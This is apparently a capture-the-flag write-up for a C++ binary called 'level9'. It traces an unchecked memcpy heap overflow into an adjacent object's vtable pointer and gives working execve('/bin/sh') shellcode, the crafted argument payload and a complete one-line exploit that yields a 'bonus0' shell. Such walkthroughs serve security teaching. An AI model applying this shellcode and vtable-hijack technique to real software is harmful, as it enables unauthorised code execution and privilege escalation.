# Assembly Analysis for level9

## 1. `main` Function — Argument Check, Two C++ Objects, Virtual Call

```assembly
0x080485f4 <+0>:    push   ebp
0x080485f5 <+1>:    mov    ebp,esp
0x080485f7 <+3>:    push   ebx
0x080485f8 <+4>:    and    esp,0xfffffff0
0x080485fb <+7>:    sub    esp,0x20
0x080485fe <+10>:   cmp    DWORD PTR [ebp+0x8],0x1
0x08048602 <+14>:   jg     0x8048610 <main+28>
0x08048604 <+16>:   mov    DWORD PTR [esp],0x1
0x0804860b <+23>:   call   0x80484f0 <_exit@plt>
0x08048610 <+28>:   mov    DWORD PTR [esp],0x6c
0x08048617 <+35>:   call   0x8048530 <_Znwj@plt>
0x0804861c <+40>:   mov    ebx,eax
0x0804861e <+42>:   mov    DWORD PTR [esp+0x4],0x5
0x08048626 <+50>:   mov    DWORD PTR [esp],ebx
0x08048629 <+53>:   call   0x80486f6 <_ZN1NC2Ei>
0x0804862e <+58>:   mov    DWORD PTR [esp+0x1c],ebx
0x08048632 <+62>:   mov    DWORD PTR [esp],0x6c
0x08048639 <+69>:   call   0x8048530 <_Znwj@plt>
0x0804863e <+74>:   mov    ebx,eax
0x08048640 <+76>:   mov    DWORD PTR [esp+0x4],0x6
0x08048648 <+84>:   mov    DWORD PTR [esp],ebx
0x0804864b <+87>:   call   0x80486f6 <_ZN1NC2Ei>
0x08048650 <+92>:   mov    DWORD PTR [esp+0x18],ebx
0x08048654 <+96>:   mov    eax,DWORD PTR [esp+0x1c]
0x08048658 <+100>:  mov    DWORD PTR [esp+0x14],eax
0x0804865c <+104>:  mov    eax,DWORD PTR [esp+0x18]
0x08048660 <+108>:  mov    DWORD PTR [esp+0x10],eax
0x08048664 <+112>:  mov    eax,DWORD PTR [ebp+0xc]
0x08048667 <+115>:  add    eax,0x4
0x0804866a <+118>:  mov    eax,DWORD PTR [eax]
0x0804866c <+120>:  mov    DWORD PTR [esp+0x4],eax
0x08048670 <+124>:  mov    eax,DWORD PTR [esp+0x14]
0x08048674 <+128>:  mov    DWORD PTR [esp],eax
0x08048677 <+131>:  call   0x804870e <_ZN1N13setAnnotationEPc>
0x0804867c <+136>:  mov    eax,DWORD PTR [esp+0x10]
0x08048680 <+140>:  mov    eax,DWORD PTR [eax]
0x08048682 <+142>:  mov    edx,DWORD PTR [eax]
0x08048684 <+144>:  mov    eax,DWORD PTR [esp+0x14]
0x08048688 <+148>:  mov    DWORD PTR [esp+0x4],eax
0x0804868c <+152>:  mov    eax,DWORD PTR [esp+0x10]
0x08048690 <+156>:  mov    DWORD PTR [esp],eax
0x08048693 <+159>:  call   edx
0x08048695 <+161>:  mov    ebx,DWORD PTR [ebp-0x4]
0x08048698 <+164>:  leave
0x08048699 <+165>:  ret
```

Demangled with `c++filt`:

```text
$ c++filt _Znwj
operator new(unsigned int)
```

This confirms the binary is C++. The control flow is:

1. Exit if no argument is given.
2. `operator new(0x6c)` (108 bytes) twice — allocates two objects, `A` and
   `B`, each constructed via `_ZN1NC2Ei` (`N::N(int)`) with `5` and `6`
   respectively.
3. `setAnnotation(A, argv[1])` — copies `argv[1]`'s contents into object
   `A` (internally implemented with `memcpy`, with no apparent length
   bound relative to the allocation).
4. The program then dereferences object `B`'s contents **twice**
   (`eax = *(eax)`, `edx = *(eax)`) and finally **calls** the resulting
   address (`call edx`) — this is the classic machine-code pattern for a
   C++ **virtual function call**: object → vtable pointer → function
   pointer → call.

## 2. The Overflow Primitive: `memcpy` in `setAnnotation`

```text
(gdb) info function
...
0x08048510  memcpy
0x08048510  memcpy@plt
```

- `setAnnotation` uses `memcpy()` internally to copy `argv[1]` into
  object `A`'s 108-byte allocation, with no check tying the copy length to
  that allocation's size.
- Since `A` and `B` are both allocated via `operator new` back-to-back,
  they are likely to sit **adjacent** on the heap — a long enough
  `argv[1]` can overflow past `A`'s own storage and corrupt the start of
  `B`, which is exactly the memory read by the double-dereference /
  virtual-call sequence above.

## 3. Finding the Offset

```text
$ gdb level9
(gdb) r 'AAAABBBBCCCCDDDD...zzzz'
Program received signal SIGSEGV, Segmentation fault.
0x08048682 in main ()

(gdb) i r
eax   0x62626262
edx   0x0804a0dc
```

- The crash occurs at `main+142` (`mov edx,[eax]`), with `eax` holding
  `0x62626262` ("bbbb") — an address that doesn't exist, so the read
  faults.

```text
$ ./get_offset.py 62626262
bbbb => offset = 108
```

- Byte offset **108** in `argv[1]` ends up controlling the value read at
  this stage of the virtual call.

## 4. Tracing the Two Dereferences Step by Step

A breakpoint at `main+136` followed by single-stepping (`si`) shows exactly
what each dereference reads:

```text
(gdb) x/x $eax
0x804a00c: 0x41414141        ; "AAAA" — offset 0 of argv[1]

(gdb) si
(gdb) x/x $eax
0x804a078: 0x62626262        ; "bbbb" — offset 108 of argv[1]

(gdb) si
Cannot access memory at address 0x62626262   ; crash: 3rd dereference
```

Interpreting this:

- `0x804a00c` is a location inside object `A` holding **offset 0** of
  `argv[1]`'s content (written there by `setAnnotation`).
- `0x804a078` is object `B`'s first field — corrupted by the overflow to
  hold **offset 108** of `argv[1]`'s content.
- The program's logic is effectively:
  ```
  eax = B->vtable_ptr;      // mov eax,[esp+0x10] ; mov eax,[eax]
                            // this reads *B*, whose content we control
                            // via offset 108 of our overflow
  edx = *(eax);             // this treats that value as a pointer and
                            // reads a "function pointer" from it
  call edx;                 // calls whatever address ended up in edx
  ```
- Both the "vtable pointer" (what `B`'s first field holds) and the final
  "function pointer" (what that address points to) are fully attacker
  controlled through two different byte offsets of the same input.

## 5. The Write-What-Where Relationship

- **Offset 0** of `argv[1]` is written to `0x804a00c` (inside object `A`).
  Its value becomes whatever the *first* dereference in the virtual-call
  sequence reads.
- **Offset 108** of `argv[1]` overflows into object `B`'s first field. Its
  value becomes the address used for the *second* dereference — i.e. the
  address `edx` is read from, and `edx` is what gets called.
- Setting:
  - offset 0 = address of shellcode (in an environment variable's NOP
    sled)
  - offset 108 = address of the memory location holding offset 0's value
    (`0x0804a00c` itself)

  produces:
  ```
  eax = *(0x0804a00c) = shellcode address
  edx = *(shellcode address) = first bytes of the shellcode/NOP sled
  call edx                   -> executes inside the NOP sled -> shellcode runs
  ```

## 6. Hiding the Shellcode in an Environment Variable

```text
$ env -i payload=$(python -c 'print "\x90"*1000+"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"') gdb level9
(gdb) b main
(gdb) r
(gdb) x/200s environ
```

- Same technique as `level2`: a large NOP sled followed by shellcode is
  placed in an environment variable, and its address is located via
  `environ`.
- An address inside the NOP sled is chosen, e.g. `0xbffffc63`.

## 7. Building the Exploit Payload

```text
$ python -c 'print "\x63\xfc\xff\xbf"+"B"*104+"\x0c\xa0\x04\x08"'
```

- `\x63\xfc\xff\xbf` — address of the NOP sled (`0xbffffc63`,
  little-endian) — written at offset 0.
- `"B"*104` — padding from offset 4 up to offset 108.
- `\x0c\xa0\x04\x08` — address `0x0804a00c` (little-endian), the location
  where offset 0's value was written — written at offset 108.

## 8. Execution

```text
$ env -i payload=$(python -c 'print "\x90"*1000+"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"') ./level9 $(python -c 'print "\x63\xfc\xff\xbf"+"B"*104+"\x0c\xa0\x04\x08"')
$ whoami
bonus0
```

- The `memcpy` overflow in `setAnnotation` corrupts object `B`'s first
  field with the address `0x0804a00c`.
- The program's virtual-call sequence treats that as a vtable pointer,
  dereferences it to get the shellcode's address, and calls it.
- Execution lands in the NOP sled, slides into the shellcode, and spawns a
  shell — confirmed by `whoami` returning `bonus0`.

## Conclusion

`level9` is a C++ binary where an unchecked `memcpy()` inside
`setAnnotation()` overflows from one heap-allocated object into an
adjacent one. The corrupted object is then used in a virtual-function-call
sequence (object → "vtable pointer" → function pointer → call), giving the
exploit control over both pointers involved. By placing the address of a
shellcode (hidden in an environment variable, as in `level2`) at offset 0
of the input, and the address of that same location at offset 108
(overwriting the adjacent object), the virtual call is hijacked into
executing the shellcode, yielding a `bonus0` shell.

**Exploit:**
```bash
env -i payload=$(python -c 'print "\x90"*1000+"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"') ./level9 $(python -c 'print "\x63\xfc\xff\xbf"+"B"*104+"\x0c\xa0\x04\x08"')
```
